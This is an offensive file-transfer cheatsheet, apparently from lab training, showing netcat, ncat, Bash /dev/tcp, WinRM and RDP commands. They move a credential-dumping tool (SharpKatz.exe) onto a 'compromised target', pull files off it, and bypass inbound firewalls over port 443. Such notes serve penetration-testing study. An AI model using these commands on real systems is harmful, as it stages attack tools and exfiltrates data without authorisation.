## Miscellaneous File Transfers — Commands & Tools Cheatsheet (Windows & Linux)

### Quick Placeholder Guide

* `<TARGET_IP>`: IP address of the compromised target machine (e.g., `192.168.49.128`).
* `<KALI_IP>`: IP address of your Kali attack machine (e.g., `10.10.17.197`).
* `<PORT>`: Listening TCP port for the transfer (e.g., `8000` or `443`).
* `<FILE_NAME>`: Name of the file being sent or received (e.g., `SharpKatz.exe`).
* `<REMOTE_HOST>`: Hostname of the remote Windows target for WinRM (e.g., `DATABASE01`).
* `<LOCAL_PATH>`: Full path of the file or folder on the local host (e.g., `C:\samplefile.txt`).
* `<REMOTE_PATH>`: Full path of the file or folder on the remote host (e.g., `C:\Users\Administrator\Desktop\`).
* `<DOMAIN>`: Active Directory domain name (e.g., `HTB`).
* `<USERNAME>`: Username for RDP login (e.g., `administrator`).
* `<PASSWORD>`: Password for RDP login (e.g., `Password0@`).
* `<SHARE_NAME>`: Drive share name inside `\\tsclient\` (e.g., `linux`).
* `<LOCAL_FOLDER>`: Local folder path on Kali to mount over RDP (e.g., `/home/kali/share`).

---

### 1. Netcat (`nc`) & Ncat (`ncat`) — Both Windows & Linux (Push Method)

* **Use Case:** Push a file directly from your Kali attack machine to a target machine when inbound ports on the target are open and not blocked by a firewall.

#### A. Target: Listen with Original Netcat (`nc`)

**Template:**

```bash
nc -l -p <PORT> > <FILE_NAME>
```

**Example:**

```bash
nc -l -p 8000 > SharpKatz.exe
```

#### B. Target: Listen with Ncat (`--recv-only` auto-closes connection after transfer)

**Template:**

```bash
ncat -l -p <PORT> --recv-only > <FILE_NAME>
```

**Example:**

```bash
ncat -l -p 8000 --recv-only > SharpKatz.exe
```

#### C. Attack Host: Send File with Original Netcat (`-q 0` auto-exits after EOF)

**Template:**

```bash
nc -q 0 <TARGET_IP> <PORT> < <FILE_NAME>
```

**Example:**

```bash
nc -q 0 192.168.49.128 8000 < SharpKatz.exe
```

#### D. Attack Host: Send File with Ncat (`--send-only` auto-exits after sending)

**Template:**

```bash
ncat --send-only <TARGET_IP> <PORT> < <FILE_NAME>
```

**Example:**

```bash
ncat --send-only 192.168.49.128 8000 < SharpKatz.exe
```

---

### 2. Netcat (`nc`) & Ncat (`ncat`) — Both Windows & Linux (Pull / Firewall Bypass)

* **Use Case:** Bypass target inbound firewalls by hosting the file on your Kali machine (such as on common port `443`) and having the target initiate an outbound connection to pull the file.

#### A. Attack Host: Serve File with Original Netcat

**Template:**

```bash
sudo nc -l -p <PORT> -q 0 < <FILE_NAME>
```

**Example:**

```bash
sudo nc -l -p 443 -q 0 < SharpKatz.exe
```

#### B. Attack Host: Serve File with Ncat

**Template:**

```bash
sudo ncat -l -p <PORT> --send-only < <FILE_NAME>
```

**Example:**

```bash
sudo ncat -l -p 443 --send-only < SharpKatz.exe
```

#### C. Target: Receive File with Original Netcat

**Template:**

```bash
nc <KALI_IP> <PORT> > <FILE_NAME>
```

**Example:**

```bash
nc 10.10.17.197 443 > SharpKatz.exe
```

#### D. Target: Receive File with Ncat

**Template:**

```bash
ncat <KALI_IP> <PORT> --recv-only > <FILE_NAME>
```

**Example:**

```bash
ncat 10.10.17.197 443 --recv-only > SharpKatz.exe
```

---

### 3. Bash `/dev/tcp/` Pseudo-Device — Linux Target Only

* **Use Case:** Download files onto a Linux target over a raw TCP connection when neither `nc` nor `ncat` is installed on the target system.

**Template:**

```bash
cat < /dev/tcp/<KALI_IP>/<PORT> > <FILE_NAME>
```

**Example:**

```bash
cat < /dev/tcp/10.10.17.197/443 > SharpKatz.exe
```

---

### 4. PowerShell Remoting / WinRM (`New-PSSession` & `Copy-Item`) — Windows Target Only

* **Use Case:** Transfer files between Windows hosts over WinRM (`TCP/5985` or `TCP/5986`) when HTTP, HTTPS, and SMB are blocked, provided you have administrative or `Remote Management Users` privileges.

#### A. Verify WinRM Port `5985` Connectivity

**Template:**

```powershell
Test-NetConnection -ComputerName <REMOTE_HOST> -Port 5985
```

**Example:**

```powershell
Test-NetConnection -ComputerName DATABASE01 -Port 5985
```

#### B. Create Remote PowerShell Session

**Template:**

```powershell
$Session = New-PSSession -ComputerName <REMOTE_HOST>
```

**Example:**

```powershell
$Session = New-PSSession -ComputerName DATABASE01
```

#### C. Upload File to Remote Session (`-ToSession`)

**Template:**

```powershell
Copy-Item -Path <LOCAL_PATH> -ToSession $Session -Destination <REMOTE_PATH>
```

**Example:**

```powershell
Copy-Item -Path C:\samplefile.txt -ToSession $Session -Destination C:\Users\Administrator\Desktop\
```

#### D. Download File from Remote Session (`-FromSession`)

**Template:**

```powershell
Copy-Item -Path "<REMOTE_PATH>" -Destination <LOCAL_PATH> -FromSession $Session
```

**Example:**

```powershell
Copy-Item -Path "C:\Users\Administrator\Desktop\DATABASE.txt" -Destination C:\ -FromSession $Session
```

---

### 5. RDP Drive Mounting (`rdesktop` & `xfreerdp`) — Windows Target Only (from Linux)

* **Use Case:** Mount a local Kali folder as a network drive (`\\tsclient\<SHARE_NAME>`) inside a Windows RDP session to transfer files reliably when clipboard copy-paste is disabled or fails.

#### A. Mount Local Folder using `rdesktop`

**Template:**

```bash
rdesktop <TARGET_IP> -d <DOMAIN> -u <USERNAME> -p '<PASSWORD>' -r disk:<SHARE_NAME>='<LOCAL_FOLDER>'
```

**Example:**

```bash
rdesktop 10.10.10.132 -d HTB -u administrator -p 'Password0@' -r disk:linux='/home/user/rdesktop/files'
```

#### B. Mount Local Folder using `xfreerdp`

**Template:**

```bash
xfreerdp /v:<TARGET_IP> /d:<DOMAIN> /u:<USERNAME> /p:'<PASSWORD>' /drive:<SHARE_NAME>,<LOCAL_FOLDER>
```

**Example:**

```bash
xfreerdp /v:10.10.10.132 /d:HTB /u:administrator /p:'Password0@' /drive:linux,/home/plaintext/htb/academy/filetransfer
```

#### C. Access Mounted Drive Inside Windows CLI

**Template:**

```cmd
dir \\tsclient\<SHARE_NAME>
```

**Example:**

```cmd
dir \\tsclient\linux
```
